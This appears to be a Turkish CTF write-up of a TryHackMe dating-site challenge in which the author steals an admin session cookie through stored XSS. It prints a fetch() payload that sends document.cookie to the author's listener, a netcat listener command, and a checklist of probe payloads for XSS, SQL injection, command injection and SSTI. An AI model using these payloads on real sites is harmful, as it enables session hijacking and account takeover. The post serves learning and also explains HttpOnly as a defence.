---
no: 12
title: "Cupid's Matchmaker: Stored XSS ile Cookie Çalma"
summary: "Bir eşleştirme sitesinde, formu inceleyen admin'in cookie'sini stored XSS ile çaldığım CTF. Bir formla karşılaşınca izlediğim yol ve reflected/stored XSS farkı üzerine notlar."
section: ctf
tags: [ctf, tryhackme, xss, stored xss, cookie]
---

Bu sefer bir CTF çözdüm: Cupid's Matchmaker, bir eşleştirme sitesi. Flag'i almak için formu inceleyen admin'in cookie'sini stored XSS ile çalmak gerekiyordu. Hem nasıl çözdüğümü hem de buradan ne öğrendiğimi yazıyorum.

## Keşif

İlk iş dizinleri taradım:

```bash
ffuf -u http://10.112.180.178:5000/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

`admin`, `login`, `logout` ve `survey` çıktı.

![ffuf dizin taraması sonucunda admin, login, logout ve survey dizinleri bulundu](/images/012/ffuf-recon.png)

`admin`'e girmeye çalışınca "access denied" deyip beni login'e attı. Yani admin paneline girmek için admin'in oturumu lazım. Cookie çalma fikri de buradan çıktı zaten.

## Bir form görünce ilk ne yapıyorum?

Asıl hedef `survey`'deki form. Burada kendime bir rutin oturttum: Önce formu normal doldurup gönderiyorum, network'te request'e, response'a ve cookie'lere bakıyorum. Web açıklarını denemeye ancak ondan sonra başlıyorum.

## Reflected mı stored mı?

XSS'ten başladım. İkisini ayırmak önemli:

- **Reflected XSS:** Yazdığım şey anında bana geri yansıyor, client-side çalışıyor. Klasik `alert` örneği.
- **Stored XSS:** Yazdığım şey sunucuda kaydoluyor, sayfayı başkası açınca onun tarayıcısında çalışıyor.

Formun açıklamasında "ekibimiz cevaplarınızı tek tek inceleyecek" gibi bir şey yazıyordu. Yani girdiğimi birileri okuyacak. Stored XSS için bundan iyisi can sağlığı.

## Cookie'yi stored XSS ile çalmak

`name` alanına, karşı tarafın cookie'sini benim IP'me yollayan bir script yazdım:

```html
<script>fetch('http://10.112.68.31:8000/?c='+document.cookie)</script>
```

![survey formunun name alanına girilen, cookie çalan script payload'ı](/images/012/stored-xss-payload.png)

Formu inceleyen admin (ya da onu taklit eden bot) bu script'i kendi tarayıcısında çalıştırınca, cookie'si benim dinlediğim yere düşecek.

Cookie'yi yakalamak için kendi makinemde netcat ile bir port açıp dinledim:

```bash
nc -lvnp 8000
```

Formu gönderdikten biraz sonra bağlantı geldi, cookie elime düştü. Flag de onun içindeydi:

![netcat dinleyicisine düşen istek; cookie değerinin içinde flag görünüyor](/images/012/cookie-capture.png)

(User-Agent'ta `HeadlessChrome` yazması, formu bir botun açtığını gösteriyor. Bu challenge'larda "kurban" genelde headless bir tarayıcı oluyor.)

## Sonradan öğrendiklerim

Challenge bitti ama kafama birkaç şey takıldı, onları ayrıca sordum. Buraya da yazayım, asıl kıymetli kısım bu çünkü.

### Çaldığım cookie'yle ne yapabilirim?

Çaldığım şey aslında bir session cookie'si. Site, giriş yapınca bana bir oturum cookie'si veriyor, sonraki her istekte bunu otomatik yolluyorum, sunucu da "bu kişi şu kullanıcı" diye tanıyor. Dolayısıyla admin'in cookie'sini ele geçirince onun oturumunu devralmış oluyorum. Birinin yerine geçebilmemin sebebi tam olarak bu. Pratikte cookie'yi kendi isteğime koyup (ya da tarayıcıya yapıştırıp) admin gibi davranabiliyorum.

### HttpOnly: neden bazen hiç çalışmaz

Ben bu challenge'da HttpOnly'ye hiç bakmamıştım, sonradan öğrendim. HttpOnly, cookie'nin üstünde bir bayrak. Tarayıcıya diyor ki: "Bu cookie'yi isteklerle yollamaya devam et ama JavaScript'in görmesine izin verme." Yani cookie normal çalışıyor, her istekte gidiyor, ama `document.cookie` yazınca listede görünmüyor.

Bunun benim için anlamı şu: Cookie HttpOnly olsaydı, `<script>fetch('.../?c='+document.cookie)</script>` payload'um boş dönerdi, hiçbir şey çalamazdım. Burada boş dönmedi, demek ki HttpOnly yokmuş. Yani farkında olmadan onu da test etmişim: Payload çalıştıysa HttpOnly yok demektir.

Peki baştan kontrol etmek isteseydim nereye bakardım? Formu gönderdiğim request'e değil, bana cookie'yi veren response'a. Orada `Set-Cookie` satırı olur, yanında HttpOnly yazıyorsa korumalı demektir:

```
Set-Cookie: session=a1b2c3; HttpOnly; Secure; SameSite=Lax
```

En pratik yolu ise DevTools: F12 > Application > Cookies, siteyi seç, HttpOnly sütununda tik var mı diye bak.

### Cookie, header, gizli alan tam olarak ne?

Bunları da netleştireyim, formla uğraşırken bakılacak yerler:

- **Header:** İstek ve cevaplardaki `anahtar: değer` satırları. Üst-veri taşıyorlar (`Content-Type`, `User-Agent` gibi). Cookie bile aslında bir header içinde gidiyor: `Cookie: session=...`.
- **Cookie:** Tarayıcının sakladığı küçük veri. En yaygın hali session, yukarıda anlattığım gibi. Çalınınca başkasının yerine geçmeni sağlayan şey bu.
- **Gizli alanlar (hidden fields):** Formdaki `<input type="hidden">` elemanları. Kullanıcıya görünmüyor ama form gönderilince beraber gidiyor. İçinde genelde CSRF token, kullanıcı ID'si, fiyat, durum bilgisi olur. İlginç olan şu: Bunlar değiştirilebiliyor. `user_id=5`'i `1` yaparsam başkasının verisine düşer miyim (IDOR)? `price=100`'ü `1` yaparsam? Sayfa kaynağında (Ctrl+U) ya da DevTools'ta görülüyor.

### Bir form görünce aklıma gelmesi gerekenler

Kendime küçük bir kontrol listesi çıkardım. Her input için "buraya ne sokabilirim" diye düşünüyorum:

| Zafiyet | Ne denerim | İpucu |
|---|---|---|
| **XSS** | `<script>`, `"><img src=x onerror=...>` | Girdim bir yerde HTML olarak basılıyor mu? |
| **SQL Injection** | `'`, `' OR 1=1--` | Girdi veritabanı sorgusuna gidiyor mu, hata değişiyor mu? |
| **CSRF** | Token var mı? | Gizli alanda/header'da anti-CSRF token yoksa |
| **IDOR** | Gizli alandaki ID'yi değiştir | `user_id`, `order_id` gibi |
| **Fiyat/rol oynama** | `price`, `role`, `qty` değerini değiştir | İş mantığı açığı |
| **Command Injection** | `; ls`, `\| whoami` | Girdi sistem komutuna gidiyorsa |
| **SSTI** | `{{7*7}}` → 49 dönüyorsa | Template motoru işliyorsa |
| **File Upload** | Dosya alanı varsa uzantı/shell denemeleri | Resim yerine `.php` vs. |
| **Open Redirect** | `?next=`, `?url=` alanları | Başka siteye yönlendirebiliyor musun |

Pratik refleks de şu: Her input'a önce bir `'` bir de `<b>test</b>` sok, cevaba bak. Tırnak hata verdiriyorsa SQLi tarafına bak, `<b>test</b>` kalın yazı olarak basılıyorsa XSS var demektir. Bu iki küçük deneme çoğu kapıyı aralıyor.

> **Lesson learned**
> Stored XSS'in özü şu: Yazdığım yeri benden daha yetkili biri okuyorsa, onun adına iş yaptırabiliyorum. Bir formda "ekibimiz inceleyecek" ya da "yorumun yayınlanacak" gibi bir cümle görürsem aklıma ilk stored XSS gelmeli. Bir de forma dokunmadan önce istek/yanıt ve cookie'lere bakmayı refleks haline getirmeliyim.
